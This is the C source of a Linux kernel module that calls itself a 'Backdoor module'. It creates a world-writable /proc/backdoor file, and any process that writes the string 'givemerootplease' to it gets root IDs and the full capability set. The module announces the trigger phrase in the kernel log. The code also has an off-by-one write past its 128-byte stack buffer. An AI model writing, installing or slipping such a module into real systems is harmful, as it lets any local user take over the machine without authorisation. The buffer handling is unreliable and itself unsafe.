#include <linux/module.h>
#include <linux/proc_fs.h>
#include <linux/uaccess.h>
#include <linux/cred.h>
#include <linux/capability.h>

#define MAGIC_STRING "givemerootplease"
#define MAX_LENGTH 128

MODULE_LICENSE("GPL");
MODULE_AUTHOR("KDA");
MODULE_DESCRIPTION("Backdoor module");

static struct proc_dir_entry *proc_entry;

static ssize_t backdoor_write(struct file *file, const char __user *buf,
                               size_t count, loff_t *pos)
{
    char kbuf[MAX_LENGTH];
    struct cred *new_cred;

    size_t to_copy = min(count, MAX_LENGTH);

    if (copy_from_user(kbuf, buf, to_copy))
    return -EFAULT;

    kbuf[to_copy] = '\0';

    if (strcmp(kbuf, MAGIC_STRING) != 0) {
        return to_copy;  
    }

    new_cred = prepare_creds();
    if (!new_cred)
        return -ENOMEM;

    new_cred->uid = GLOBAL_ROOT_UID;
    new_cred->gid = GLOBAL_ROOT_GID;
    new_cred->euid = GLOBAL_ROOT_UID;
    new_cred->egid = GLOBAL_ROOT_GID;
    new_cred->suid = GLOBAL_ROOT_UID;
    new_cred->sgid = GLOBAL_ROOT_GID;
    new_cred->fsuid = GLOBAL_ROOT_UID;
    new_cred->fsgid = GLOBAL_ROOT_GID;

    new_cred->cap_inheritable = CAP_FULL_SET;
    new_cred->cap_permitted   = CAP_FULL_SET;
    new_cred->cap_effective   = CAP_FULL_SET;
    new_cred->cap_bset        = CAP_FULL_SET;

    commit_creds(new_cred);

    pr_info("backdoor: process %d (%s) got root privileges\n",
            current->pid, current->comm);

    return to_copy;
}

static const struct proc_ops proc_fops = {
    .proc_write = backdoor_write,
};

static int __init backdoor_init(void)
{
    proc_entry = proc_create("backdoor", 0666, NULL, &proc_fops);
    if (!proc_entry) {
        pr_err("backdoor: failed to create /proc/backdoor\n");
        return -ENOMEM;
    }

    pr_info("backdoor: module loaded\n");
    pr_info("backdoor: write '%s' to /proc/backdoor to get root\n", MAGIC_STRING);
    return 0;
}

static void __exit backdoor_exit(void)
{
    proc_remove(proc_entry);
    pr_info("backdoor: module unloaded\n");
}

module_init(backdoor_init);
module_exit(backdoor_exit);